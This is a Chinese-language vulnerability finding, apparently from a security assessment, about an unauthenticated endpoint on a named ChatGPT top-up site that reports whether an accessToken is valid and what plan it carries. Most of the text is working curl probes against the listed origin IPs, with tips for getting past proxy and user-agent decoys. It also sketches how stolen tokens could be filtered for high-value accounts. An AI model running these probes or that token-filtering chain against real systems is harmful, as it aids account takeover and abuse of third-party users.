# 代充站 POST /api/sc/check-account 零鉴权 accessToken 有效性/套餐 oracle

## 1. 适用与前提

- 目标：how2cs 系代充/兑换站（本案 `gpt.how2cs.cn`，源站 `81.71.137.211:443`，`Server: nginx/1.18.0 (Ubuntu)`）；同源代码另有 `testgpt.how2cs.cn` / `43.136.58.156`。
- **零** Cookie / `Authorization` / 签名头 / 兑换凭证 / 登录态。
- 该源站按**源 IP** 分流：直连或普通出口常落到降级桩，必须用能命中真实实例的出口（本案为外部 GW 代理，sid 每次随机），并以 `Host: <域名>` 指定业务 vhost。
- 只做只读核验：**不要**提交任何真实/收集到的 accessToken。

## 2. 判据链（缺一不可）

### 0) 门禁自检（必须先做，否则后面全是假结论）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
IP=<ORIGIN_IP>; H=<DOMAIN>
curl -sS -k -m 15 --proxy "http://<GW_HOST>:<PORT>" \
     -U '<proxy-user>-region-Rand-sid-<8位随机hex>-t-15:<proxy-pass>' \
     -A "$UA" -H "Host: $H" \
     "https://$IP/api/order/prices" -o gate.bin -w '\n[%{http_code} %{size_download}B]\n'
md5sum gate.bin    # 期望 200 / 824B / d4aa29bf330f3aff2e3a13efc62d0556
```

三态判别（这条是全部结论的地基）：

| 现象 | 含义 |
|---|---|
| **200 / 824B** 且 md5 吻合 | 命中真实生产实例 |
| 200 / 16~17B `{"success":true}` | 前置层按 UA 分流出的**伪成功桩**（curl 默认 UA 最容易中） |
| 200 / 207B | 降级桩（该出口/该源被分流） |
| TLS EOF / RST / 000 | 信道不通，换出口或改用直连+`--resolve` |

### 1) 零鉴权已挂载

```bash
curl -sS -k -m 20 --proxy "http://<GW_HOST>:<PORT>" -U '<...>' -A "$UA" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  -H "Origin: https://$H" -H 'Accept: application/json, text/plain, */*' \
  -X POST "https://$IP/api/sc/check-account" -d '{}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```

期望：

```
HTTP 400 / 135B
{"code":"invalid_request","decision":"error","message":"请提供完整账户信息。","success":false}
```

拿到**业务级参数校验文案**（而不是 404 / 统一 401/403 / 16B 桩）即证明：路由已挂载，且 Cookie/Token/签名完全不参与门禁。

### 2) 按真实契约提交伪造 Session → 结构化业务判定

```bash
BODY='{"token":"{\"user\":{\"email\":\"probe-a@example.com\"},\"accessToken\":\"ZZQTEST-PROBE-A\"}","allow_cancel":true}'
curl -sS -k -m 20 --proxy "http://<GW_HOST>:<PORT>" -U '<...>' -A "$UA" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  -X POST "https://$IP/api/sc/check-account" -d "$BODY" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

期望 200 / 438B：

```json
{"behavior":"warn","cancel_result":"not_attempted","code":"token_expired","decision":"error",
 "message":"当前账户 Session 已过期，请退出 GPT 并重新登录，获取最新 Session 后重试；若多次失败，请换个浏览器登录 GPT 后重新获取。",
 "plan":"unknown","success":false}
```

响应字段全集（实测）：`behavior / cancel_result / code / decision / message / plan / success`。
`token` 字段的内容是**字符串化的 Session JSON**（内含 `user.email`、`accessToken`），不是裸 token。

### 3) 差分验证：不是固定桩 / 不是 catch-all

| 输入 | 结果 | 说明 |
|---|---|---|
| 伪造 Session（accessToken=`ZZQTEST-PROBE-A`） | 200 / **438B** / code=`token_expired` | 判失效分支 |
| 另一份伪造 Session（不同 email/accessToken） | 200 / 438B / **md5 与上者相同** | 同分支模板复用，属正常 |
| `"token":"not-json"` | 200 / **636B** / code=`account_unverified`，文案「暂时未能确认账户状态…」 | **体积与 code 同时变化 ⇒ 服务端真实解析 Session 并分派** |

### 4) 服务端不做本地 exp 分流（判定来自上游实核验）

构造结构合法、但 `exp` 分别 = now-365d 与 now+3y 的两份自造 HS256 JWT
（`alg=HS256 / kid=<fake> / iss=auth.openai.com / aud=api.openai.com / chatgpt_plan_type=plus`），
连同完整 Session JSON 提交 → 两者均落 **200 / 438B / md5=f57d399a6b0591e340b6f533a427d086**（逐字节相同）。

旁证：同族 `/api/sc/resubmit` 带 token 请求耗时 **4.13s**，空体仅 **1.29s** ⇒ 带 token 会触发上游往返。

### 5) 同族 /api/sc/resubmit（同为零鉴权挂载，但首字段是兑换凭证）

```
POST /api/sc/resubmit  {}                                       -> 400 / 81B {"code":"bad_format","message":"请输入兑换凭证"}
POST /api/sc/resubmit  {"token":"<同一伪造 Session>"}            -> 400 / 81B / md5=02fe322dacf37f006f5f6b68889baa7b（逐字节同形）
```

⇒ 该端点零鉴权可达，但在**读第一字段时就要 `card_key`**；与离线结论「71499 个已落盘 JS 中零调用点、遗留/后台专用路由」吻合。
**写面止步于此**：不提交任何 card_key，不核销、不建单。

### 6) 响应头特征

```
Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json
Cache-Control: no-store
Access-Control-Allow-Origin: <按 Origin 回显>
```

## 3. 结论

- 该接口产品定位是让未登录用户自检粘贴的 Session，零 Cookie 属设计预期；**风险点在于无任何前置门槛**（不需兑换凭证、不需登录、无人机校验、本轮未见速率限制），且响应回吐 `decision / code / plan`。
- 等价于一个**免费、可批量**的「任意 ChatGPT accessToken → 有效/失效 + 套餐档位」判定器：与收集侧（页面型取 token）拼合，即 `批量提取 → 零成本筛出有效且高套餐 token → 只对高价值账号执行兑换/滥用`。
- 定级 medium：需先持有他人 token 才能发挥价值；泄露内容限于该 token 自身有效性与套餐档位，不能直接读账号数据或横向服务器。
- **未覆盖**：因边界禁止提交真实 accessToken，`plan` 在真实有效 token 下的具体回吐值（plus / pro）属推断，未实测。

## 4. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 200 / 16~17B `{"success":true}` | 前置层 UA 分流伪成功桩 → 换桌面浏览器 UA |
| 200 / 207B | 降级桩，当前出口被分流 → 换出口（本案用随机 sid 的 GW 代理命中） |
| 404 / 静态页 | 没带 `Host: <域名>`，打到默认站点/前置层 |
| TLS EOF / RST / 000 | 走本机 mitm 或被目标拉黑；换信道，或 `--resolve <domain>:443:<IP>` 直连 |
| 400 但不是 135B / 不是 `invalid_request` | 字段名变了（`token` / `allow_cancel`），从同站前端 bundle 现取契约，别抄死值 |
| 一直被回 `token_expired` | 正常——本次全为现场生成的 `example.com` 假值；这正是 oracle 的「判失效」分支 |
| 拿到 200 且 code 不是 error | 说明提交的 token 真实有效 → **立即停手**，不要继续核销/兑换 |

## 5. 关联面

- `/api/sc/redeem`：零鉴权三段错误契约（有效兑换凭证 × 完整目标账户会话），6 发零 200，兑换闭环不可达。
- `/api/sc/status`：订单/兑换状态存在性 oracle。
- 同站 `/api/order/prices`、`/api/order/query`、`/api/invoice/status`、`/api/order/check-coupon` 等零鉴权面可组合使用。